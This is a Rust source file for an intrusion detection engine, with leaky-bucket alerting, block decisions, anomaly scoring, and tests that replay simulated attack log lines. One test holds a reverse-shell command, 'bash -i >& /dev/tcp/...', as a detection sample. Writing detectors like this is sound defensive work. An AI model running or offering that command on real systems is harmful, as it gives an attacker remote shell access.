    fn create_alert(&self, event: &SecurityEvent, rule: &BehavioralRule, eval: &BucketEvaluation) -> Alert {
        let mut metadata = rule.metadata.clone();
        metadata.extend(eval.forensics_metadata.clone());

        Alert {
            id: Uuid::new_v4(),
            timestamp: chrono::Utc::now(),
            rule_id: rule.id.clone(),
            rule_name: rule.name.clone(),
            severity: rule.severity,
            category: rule.category,
            source_ip: event.extracted.source_ip,
            dest_ip: event.extracted.dest_ip,
            message: eval.alert_message.clone().unwrap_or_else(|| format!("Rule '{}' triggered", rule.name)),
            events: vec![event.id],
            metadata,
            decision_id: None,
        }
    }

    /// Create decision from evaluation
    fn create_decision(
        &self,
        event: &SecurityEvent,
        rule: &BehavioralRule,
        action: &DecisionAction,
        eval: &BucketEvaluation,
        alert_id: Uuid,
    ) -> Option<Decision> {
        let (target, scope) = if let Some(ip) = event.extracted.source_ip {
            (DecisionTarget::Ip { ip }, aegis_common::DecisionScope::Ip)
        } else if *action == DecisionAction::Alert {
            if let Some(path) = &event.extracted.path {
                (
                    DecisionTarget::FilePath { path: path.clone() },
                    aegis_common::DecisionScope::FilePath,
                )
            } else {
                return None;
            }
        } else {
            return None;
        };

        let duration = rule
            .duration
            .map(|d| chrono::Utc::now() + chrono::Duration::seconds(d as i64));

        Some(Decision {
            id: Uuid::new_v4(),
            alert_id,
            created_at: chrono::Utc::now(),
            expires_at: duration,
            action: *action,
            scope,
            target,
            reason: eval
                .alert_message
                .clone()
                .unwrap_or_else(|| format!("Rule '{}' triggered", rule.name)),
            rule_id: rule.id.clone(),
            source: DecisionSource::Local,
            enforced: false,
            enforcement_results: HashMap::new(),
            metadata: eval.forensics_metadata.clone(),
        })
    }

    /// Update LRU access time
    fn update_lru(&self, key: &BucketKey) {
        let mut lru = self.lru_order.write();
        // Remove if exists
        lru.retain(|k| k != key);
        // Add to front (most recently used)
        lru.push_front(key.clone());
    }

    /// Evict least recently used bucket
    fn evict_lru(&self) {
        let key = {
            let mut lru = self.lru_order.write();
            lru.pop_back()
        };
        if let Some(key) = key {
            self.buckets.remove(&key);
            self.stats.buckets_evicted.fetch_add(1, Ordering::Relaxed);
        }
    }

    /// Start cleanup task for expired buckets
    async fn start_cleanup_task(&self) {
        let buckets = Arc::new(self.buckets.clone());
        let lru_order = self.lru_order.clone();
        let stats = self.stats.clone();
        let bucket_ttl = Duration::from_secs(self.config.bucket_ttl);
        let cleanup_interval = Duration::from_secs(self.config.cleanup_interval);
        let shutdown_rx = self.shutdown_tx.subscribe();

        tokio::spawn(async move {
            let mut interval = interval(cleanup_interval);
            let mut shutdown_rx = shutdown_rx;

            loop {
                tokio::select! {
                    _ = interval.tick() => {
                        let now = Instant::now();
                        let mut expired_count = 0;

                        // Collect expired keys
                        let expired_keys: Vec<BucketKey> = buckets
                            .iter()
                            .filter_map(|entry| {
                                let bucket = entry.value();
                                if now.duration_since(bucket.last_access) > bucket_ttl {
                                    Some(entry.key().clone())
                                } else {
                                    None
                                }
                            })
                            .collect();

                        // Remove expired
                        for key in expired_keys {
                            buckets.remove(&key);
                            expired_count += 1;
                        }

                        // Clean LRU
                        let mut lru = lru_order.write();
                        lru.retain(|k| buckets.contains_key(k));

                        if expired_count > 0 {
                            stats.buckets_expired.fetch_add(expired_count, Ordering::Relaxed);
                            debug!("Cleaned up {} expired buckets", expired_count);
                        }
                    }
                    _ = shutdown_rx.recv() => break,
                }
            }
        });
    }

    /// Start LRU maintenance task
    async fn start_lru_maintenance(&self) {
        let lru_order = self.lru_order.clone();
        let buckets = Arc::new(self.buckets.clone());
        let shutdown_rx = self.shutdown_tx.subscribe();

        tokio::spawn(async move {
            let mut interval = interval(Duration::from_secs(60));
            let mut shutdown_rx = shutdown_rx;

            loop {
                tokio::select! {
                    _ = interval.tick() => {
                        // Sync LRU with actual buckets
                        let mut lru = lru_order.write();
                        lru.retain(|k| buckets.contains_key(k));
                    }
                    _ = shutdown_rx.recv() => break,
                }
            }
        });
    }

    /// Get engine statistics
    pub fn stats(&self) -> EngineStatsSnapshot {
        let mut snapshot = self.stats.snapshot();
        snapshot.active_buckets = self.buckets.len();
        snapshot
    }

    /// Get all active buckets (for debugging)
    pub fn get_buckets(&self) -> Vec<BucketInfo> {
        self.buckets
            .iter()
            .map(|entry| {
                let bucket = entry.value();
                BucketInfo {
                    key: format!("{:?}", entry.key()),
                    rule_id: bucket.rule_id.clone(),
                    level: bucket.level,
                    capacity: bucket.capacity,
                    leak_speed: bucket.leak_speed,
                    trigger_count: bucket.trigger_count,
                    in_cooldown: bucket.in_cooldown,
                    event_count: bucket.events.len(),
                    last_access: bucket.last_access,
                }
            })
            .collect()
    }

    /// Shutdown the engine
    pub async fn shutdown(&self) -> Result<()> {
        let _ = self.shutdown_tx.send(());
        Ok(())
    }
}

/// Bucket info for debugging/inspection
#[derive(Debug, Clone)]
pub struct BucketInfo {
    pub key: String,
    pub rule_id: String,
    pub level: f64,
    pub capacity: u64,
    pub leak_speed: f64,
    pub trigger_count: u64,
    pub in_cooldown: bool,
    pub event_count: usize,
    pub last_access: Instant,
}

/// Anomaly detection engine (statistical + lightweight ML)
pub struct AnomalyEngine {
    config: AnomalyConfig,
    /// Rolling statistics per metric
    metrics: DashMap<String, RollingStats>,
    /// Alert sender
    alert_tx: mpsc::Sender<Alert>,
    stats: AnomalyStats,
    shutdown_tx: tokio::sync::broadcast::Sender<()>,
}

#[derive(Debug, Clone)]
pub struct AnomalyConfig {
    pub window_size: usize,
    pub z_score_threshold: f64,
    pub ewma_alpha: f64,
    pub min_samples: usize,
    pub enabled: bool,
}

impl Default for AnomalyConfig {
    fn default() -> Self {
        Self {
            window_size: 300, // 5 minutes of 1-second samples
            z_score_threshold: 3.0,
            ewma_alpha: 0.1,
            min_samples: 30,
            enabled: true,
        }
    }
}

#[derive(Debug)]
struct RollingStats {
    values: VecDeque<f64>,
    ewma_mean: f64,
    ewma_var: f64,
    count: u64,
}

impl RollingStats {
    fn new(_alpha: f64) -> Self {
        Self {
            values: VecDeque::new(),
            ewma_mean: 0.0,
            ewma_var: 0.0,
            count: 0,
        }
    }

    fn add(&mut self, value: f64, window_size: usize) {
        self.values.push_back(value);
        if self.values.len() > window_size {
            self.values.pop_front();
        }

        // Update EWMA
        if self.count == 0 {
            self.ewma_mean = value;
            self.ewma_var = 0.0;
        } else {
            let alpha = 0.1;
            let diff = value - self.ewma_mean;
            self.ewma_mean += alpha * diff;
            self.ewma_var = (1.0 - alpha) * (self.ewma_var + alpha * diff * diff);
        }
        self.count += 1;
    }

    fn z_score(&self, value: f64) -> Option<f64> {
        if self.count < 2 || self.ewma_var <= 0.0 {
            return None;
        }
        let std_dev = self.ewma_var.sqrt();
        Some((value - self.ewma_mean) / std_dev)
    }

    fn current_mean(&self) -> f64 {
        self.ewma_mean
    }

    fn current_stddev(&self) -> f64 {
        self.ewma_var.sqrt()
    }
}

#[derive(Debug, Default)]
pub struct AnomalyStats {
    pub metrics_tracked: AtomicUsize,
    pub anomalies_detected: AtomicU64,
    pub alerts_generated: AtomicU64,
}

impl AnomalyEngine {
    pub fn new(config: AnomalyConfig, alert_tx: mpsc::Sender<Alert>) -> Self {
        let (shutdown_tx, _) = tokio::sync::broadcast::channel(1);
        Self {
            config,
            metrics: DashMap::new(),
            alert_tx,
            stats: AnomalyStats::default(),
            shutdown_tx,
        }
    }

    pub async fn start(&self) -> Result<()> {
        if !self.config.enabled {
            return Ok(());
        }
        info!("Anomaly engine started");
        Ok(())
    }

    /// Record a metric value and check for anomaly
    pub fn record_metric(&self, metric_name: &str, value: f64) -> Option<Alert> {
        if !self.config.enabled {
            return None;
        }

        let alert = {
            let mut stats = self.metrics.entry(metric_name.to_string()).or_insert_with(|| RollingStats::new(self.config.ewma_alpha));
            stats.add(value, self.config.window_size);

            if stats.count >= self.config.min_samples as u64 {
                if let Some(z_score) = stats.z_score(value) {
                    if z_score.abs() > self.config.z_score_threshold {
                        self.stats.anomalies_detected.fetch_add(1, Ordering::Relaxed);

                        let alert = Alert {
                            id: Uuid::new_v4(),
                            timestamp: chrono::Utc::now(),
                            rule_id: "anomaly".to_string(),
                            rule_name: format!("Anomaly: {}", metric_name),
                            severity: if z_score.abs() > 5.0 { Severity::Critical } else { Severity::High },
                            category: EventCategory::Anomaly,
                            source_ip: None,
                            dest_ip: None,
                            message: format!("Anomaly detected in '{}': value={:.2}, z-score={:.2}, mean={:.2}, stddev={:.2}",
                                metric_name, value, z_score, stats.current_mean(), stats.current_stddev()),
                            events: vec![],
                            metadata: {
                                let mut m = HashMap::new();
                                m.insert("metric".to_string(), metric_name.to_string());
                                m.insert("value".to_string(), value.to_string());
                                m.insert("z_score".to_string(), z_score.to_string());
                                m.insert("mean".to_string(), stats.current_mean().to_string());
                                m.insert("stddev".to_string(), stats.current_stddev().to_string());
                                m
                            },
                            decision_id: None,
                        };

                        self.stats.alerts_generated.fetch_add(1, Ordering::Relaxed);
                        let _ = self.alert_tx.try_send(alert.clone());
                        Some(alert)
                    } else {
                        None
                    }
                } else {
                    None
                }
            } else {
                None
            }
        };

        // Update metric count after releasing the DashMap entry lock
        self.stats.metrics_tracked.store(self.metrics.len(), Ordering::Relaxed);
        alert
    }

    pub fn stats(&self) -> AnomalyStatsSnapshot {
        AnomalyStatsSnapshot {
            metrics_tracked: self.stats.metrics_tracked.load(Ordering::Relaxed),
            anomalies_detected: self.stats.anomalies_detected.load(Ordering::Relaxed),
            alerts_generated: self.stats.alerts_generated.load(Ordering::Relaxed),
        }
    }

    pub fn get_metrics(&self) -> HashMap<String, AnomalyMetricSnapshot> {
        self.metrics
            .iter()
            .map(|entry| {
                let s = entry.value();
                let z_score = s.values.back().and_then(|v| s.z_score(*v));
                (
                    entry.key().clone(),
                    AnomalyMetricSnapshot {
                        z_score,
                        mean: s.current_mean(),
                        stddev: s.current_stddev(),
                    },
                )
            })
            .collect()
    }

    pub async fn shutdown(&self) -> Result<()> {
        let _ = self.shutdown_tx.send(());
        Ok(())
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AnomalyMetricSnapshot {
    pub z_score: Option<f64>,
    pub mean: f64,
    pub stddev: f64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AnomalyStatsSnapshot {
    pub metrics_tracked: usize,
    pub anomalies_detected: u64,
    pub alerts_generated: u64,
}

#[cfg(test)]
mod tests {
    use super::*;
    use aegis_common::{EventPayload, ExtractedFields};
    use chrono::Utc;

    #[tokio::test]
    async fn ssh_bruteforce_triggers_on_tenth_attempt() {
        let (alert_tx, mut alert_rx) = mpsc::channel(32);
        let (decision_tx, mut decision_rx) = mpsc::channel(32);
        let engine = DetectionEngine::new(EngineConfig::default(), alert_tx, decision_tx);

        let rule_yaml = include_str!("../../aegis-rules/rules/ssh-bruteforce.yaml");
        let rule: BehavioralRule = serde_yaml::from_str(rule_yaml).expect("parse ssh rule");
        engine.add_rule(rule);

        let ip: IpAddr = "198.51.100.42".parse().unwrap();
        for i in 0..10 {
            let now = Utc::now();
            let event = SecurityEvent {
                id: Uuid::new_v4(),
                timestamp: now,
                ingested_at: now,
                source: EventSource::File {
                    path: "/var/log/auth.log".to_string(),
                    line_number: i,
                },
                category: EventCategory::Authentication,
                payload: EventPayload::Text(
                    "Failed password for invalid user admin from 198.51.100.42 port 54321 ssh2"
                        .to_string(),
                ),
                extracted: ExtractedFields {
                    source_ip: Some(ip),
                    ..Default::default()
                },
                enrichment: None,
            };
            let alerts = engine.process_event(&event).await.expect("process event");
            if i < 9 {
                assert!(alerts.is_empty(), "should not trigger before capacity 10");
            } else {
                assert_eq!(alerts.len(), 1, "should trigger on 10th event");
            }
        }

        let alert = alert_rx.try_recv().expect("alert emitted");
        assert_eq!(alert.rule_id, "ssh-bruteforce");
        assert_eq!(alert.source_ip, Some(ip));

        let decision = decision_rx.try_recv().expect("decision emitted");
        assert_eq!(decision.target, DecisionTarget::Ip { ip });
        assert_eq!(decision.action, DecisionAction::Drop);
    }

    #[test]
    fn anomaly_engine_record_metric_does_not_deadlock() {
        let (alert_tx, _alert_rx) = mpsc::channel(32);
        let engine = AnomalyEngine::new(AnomalyConfig::default(), alert_tx);
        for _ in 0..10 {
            let _ = engine.record_metric("events_ingested", 1.0);
        }
        assert_eq!(engine.stats().metrics_tracked, 1);
    }

    #[tokio::test]
    async fn threat_hunting_rules_and_killchain_scenario_trigger() {
        let (alert_tx, mut alert_rx) = mpsc::channel(64);
        let (decision_tx, mut decision_rx) = mpsc::channel(64);
        let engine = DetectionEngine::new(EngineConfig::default(), alert_tx, decision_tx);

        for rule_yaml in [
            include_str!("../../aegis-rules/rules/ssh-bruteforce.yaml"),
            include_str!("../../aegis-rules/rules/http-4xx-flood.yaml"),
            include_str!("../../aegis-rules/rules/port-scan.yaml"),
            include_str!("../../aegis-rules/rules/reverse-shell-c2.yaml"),
            include_str!("../../aegis-rules/rules/privesc-sudo-tamper.yaml"),
            include_str!("../../aegis-rules/rules/persistence-implant.yaml"),
            include_str!("../../aegis-rules/rules/distributed-password-spray.yaml"),
        ] {
            let rule: BehavioralRule = serde_yaml::from_str(rule_yaml).expect("parse rule yaml");
            engine.add_rule(rule);
        }
        let scenario: ScenarioConfig =
            serde_yaml::from_str(include_str!("../../aegis-rules/rules/killchain-recon-to-exploit.yaml"))
                .expect("parse scenario yaml");
        engine.add_scenario(scenario);

        // 1. Reverse shell T1059 triggers immediately
        let rev_ip: IpAddr = "198.51.100.200".parse().unwrap();
        let rev_event = SecurityEvent {
            id: Uuid::new_v4(),
            timestamp: Utc::now(),
            ingested_at: Utc::now(),
            source: EventSource::File {
                path: "/var/log/syslog".to_string(),
                line_number: 1,
            },
            category: EventCategory::Unknown,
            payload: EventPayload::Text("bash -i >& /dev/tcp/198.51.100.200/4444".to_string()),
            extracted: ExtractedFields {
                source_ip: Some(rev_ip),
                ..Default::default()
            },
            enrichment: None,
        };
        let alerts = engine.process_event(&rev_event).await.unwrap();
        assert!(alerts.iter().any(|a| a.rule_id == "reverse-shell-c2"));
        let dec = decision_rx.try_recv().expect("reverse shell decision");
        assert_eq!(dec.target, DecisionTarget::Ip { ip: rev_ip });
        assert_eq!(dec.action, DecisionAction::Drop);

        // 2. Privilege escalation + persistence FIM trigger without bogus 0.0.0.0 drop
        let cron_event = SecurityEvent {
            id: Uuid::new_v4(),
            timestamp: Utc::now(),
            ingested_at: Utc::now(),
            source: EventSource::Filesystem {
                path: "/etc/cron.d/backdoor".to_string(),
                event_type: aegis_common::FsEventType::Create,
            },
            category: EventCategory::FileModification,
            payload: EventPayload::Text("FIM Create on /etc/cron.d/backdoor".to_string()),
            extracted: ExtractedFields {
                path: Some("/etc/cron.d/backdoor".to_string()),
                ..Default::default()
            },
            enrichment: None,
        };
        let alerts = engine.process_event(&cron_event).await.unwrap();
        assert!(alerts.iter().any(|a| a.rule_id == "persistence-implant"));

        let sudoers_event = SecurityEvent {
            id: Uuid::new_v4(),
            timestamp: Utc::now(),
            ingested_at: Utc::now(),
            source: EventSource::Filesystem {
                path: "/etc/sudoers".to_string(),
                event_type: aegis_common::FsEventType::Modify,
            },
            category: EventCategory::FileModification,
            payload: EventPayload::Text("FIM Modify on /etc/sudoers".to_string()),
            extracted: ExtractedFields {
                path: Some("/etc/sudoers".to_string()),
                ..Default::default()
            },
            enrichment: None,
        };
        let alerts = engine.process_event(&sudoers_event).await.unwrap();
        assert!(alerts.iter().any(|a| a.rule_id == "privesc-sudo-tamper"));

        // 3. Distributed password spray across 8 distinct source IPs targeting same user
        for i in 1..=8 {
            let spray_ip: IpAddr = format!("203.0.113.{}", i).parse().unwrap();
            let ev = SecurityEvent {
                id: Uuid::new_v4(),
                timestamp: Utc::now(),
                ingested_at: Utc::now(),
                source: EventSource::File {
                    path: "/var/log/auth.log".to_string(),
                    line_number: i,
                },
                category: EventCategory::Authentication,
                payload: EventPayload::Text(format!(
                    "Failed password for admin from 203.0.113.{} port 5000{} ssh2",
                    i, i
                )),
                extracted: ExtractedFields {
                    source_ip: Some(spray_ip),
                    user_id: Some("admin".to_string()),
                    ..Default::default()
                },
                enrichment: None,
            };
            let alerts = engine.process_event(&ev).await.unwrap();
            if i == 8 {
                assert!(alerts.iter().any(|a| a.rule_id == "distributed-password-spray"));
            }
        }

        // 4. Multi-stage killchain: Stage 1 (4xx probe) -> Stage 2 (auth failure) from same IP
        while decision_rx.try_recv().is_ok() {}
        while alert_rx.try_recv().is_ok() {}

        let kc_ip: IpAddr = "198.51.100.211".parse().unwrap();
        let stage1 = SecurityEvent {
            id: Uuid::new_v4(),
            timestamp: Utc::now(),
            ingested_at: Utc::now(),
            source: EventSource::File {
                path: "/var/log/nginx/access.log".to_string(),
                line_number: 1,
            },
            category: EventCategory::WebAttack,
            payload: EventPayload::Text("198.51.100.211 GET /admin 404".to_string()),
            extracted: ExtractedFields {
                source_ip: Some(kc_ip),
                status_code: Some(404),
                path: Some("/admin".to_string()),
                ..Default::default()
            },
            enrichment: None,
        };
        engine.process_event(&stage1).await.unwrap();
        assert!(decision_rx.try_recv().is_err(), "stage 1 alone should not fire killchain");

        let stage2 = SecurityEvent {
            id: Uuid::new_v4(),
            timestamp: Utc::now(),
            ingested_at: Utc::now(),
            source: EventSource::File {
                path: "/var/log/auth.log".to_string(),
                line_number: 2,
            },
            category: EventCategory::Authentication,
            payload: EventPayload::Text(
                "Failed password for root from 198.51.100.211 port 5555 ssh2".to_string(),
            ),
            extracted: ExtractedFields {
                source_ip: Some(kc_ip),
                user_id: Some("root".to_string()),
                ..Default::default()
            },
            enrichment: None,
        };
        engine.process_event(&stage2).await.unwrap();

        let kc_dec = decision_rx.try_recv().expect("killchain 24h drop decision");
        assert_eq!(kc_dec.rule_id, "killchain-recon-to-exploit");
        assert_eq!(kc_dec.action, DecisionAction::Drop);
        assert_eq!(kc_dec.target, DecisionTarget::Ip { ip: kc_ip });
        let dur_secs = kc_dec
            .expires_at
            .unwrap()
            .signed_duration_since(kc_dec.created_at)
            .num_seconds();
        assert!((86390..=86410).contains(&dur_secs));

        // 5. Explicit unblock clears cooldown so immediate repeat reverse-shell triggers again
        engine.clear_target_cooldown(&DecisionTarget::Ip { ip: rev_ip });
        let repeat_alerts = engine.process_event(&rev_event).await.unwrap();
        assert!(repeat_alerts.iter().any(|a| a.rule_id == "reverse-shell-c2"));
    }

    #[tokio::test]
    async fn alert_and_decision_carry_aggregated_http_forensics() {
        let (alert_tx, mut alert_rx) = mpsc::channel(32);
        let (decision_tx, mut decision_rx) = mpsc::channel(32);
        let engine = DetectionEngine::new(EngineConfig::default(), alert_tx, decision_tx);

        let flood_yaml = include_str!("../../aegis-rules/rules/http-4xx-flood.yaml");
        engine.add_rule(serde_yaml::from_str(flood_yaml).unwrap());

        let ip: IpAddr = "34.97.66.243".parse().unwrap();
        for i in 0..50usize {
            let path = format!("/.env.probe{}", i);
            let ev = SecurityEvent {
                id: Uuid::new_v4(),
                timestamp: Utc::now(),
                ingested_at: Utc::now(),
                source: EventSource::File {
                    path: "/var/log/apache2/breachhunters-access.log".to_string(),
                    line_number: i as u64 + 1,
                },
                category: EventCategory::WebAttack,
                payload: EventPayload::Text(format!("GET {} -> 404", path)),
                extracted: ExtractedFields {
                    source_ip: Some(ip),
                    service: Some("breachhunters.com".to_string()),
                    method: Some("GET".to_string()),
                    path: Some(path),
                    status_code: Some(404),
                    ..Default::default()
                },
                enrichment: None,
            };
            engine.process_event(&ev).await.unwrap();
        }

        let alert = alert_rx.try_recv().expect("expected http-4xx-flood alert");
        let decision = decision_rx
            .try_recv()
            .expect("expected http-4xx-flood decision");

        assert_eq!(
            alert.metadata.get("site").map(String::as_str),
            Some("breachhunters.com")
        );
        assert_eq!(
            alert.metadata.get("status_codes").map(String::as_str),
            Some("404 (50)")
        );
        assert!(alert
            .metadata
            .get("sample_requests")
            .map_or(false, |s| s.contains("/.env.probe")));
        assert_eq!(
            decision.metadata.get("site").map(String::as_str),
            Some("breachhunters.com")
        );
    }
}